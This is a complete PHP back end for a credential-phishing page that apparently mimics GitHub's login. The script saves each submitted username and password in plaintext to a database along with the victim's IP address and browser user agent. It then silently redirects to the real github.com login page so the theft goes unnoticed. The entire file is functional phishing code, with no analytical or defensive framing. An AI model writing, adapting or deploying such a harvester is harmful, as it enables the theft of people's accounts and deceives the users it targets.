<?php
error_reporting(E_ALL);
ini_set('display_errors', 1);

require_once 'config.php';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = $_POST['username'] ?? '';
    $senha = $_POST['password'] ?? '';
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
    $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';

    if (!empty($usuario) && !empty($senha)) {
        try {
            $stmt = $pdo->prepare("INSERT INTO usuarios (usuario, senha, ip_address, user_agent) VALUES (?, ?, ?, ?)");
            $stmt->execute([$usuario, $senha, $ip, $userAgent]);
            
            // Redireciona para GitHub
            header("Location: https://github.com/login");
            exit;
        } catch(PDOException $e) {
            error_log("Erro ao salvar: " . $e->getMessage());
            header("Location: https://github.com/login");
            exit;
        }
    } else {
        header("Location: index.html");
        exit;
    }
} else {
    header("Location: index.html");
    exit;
}
?>
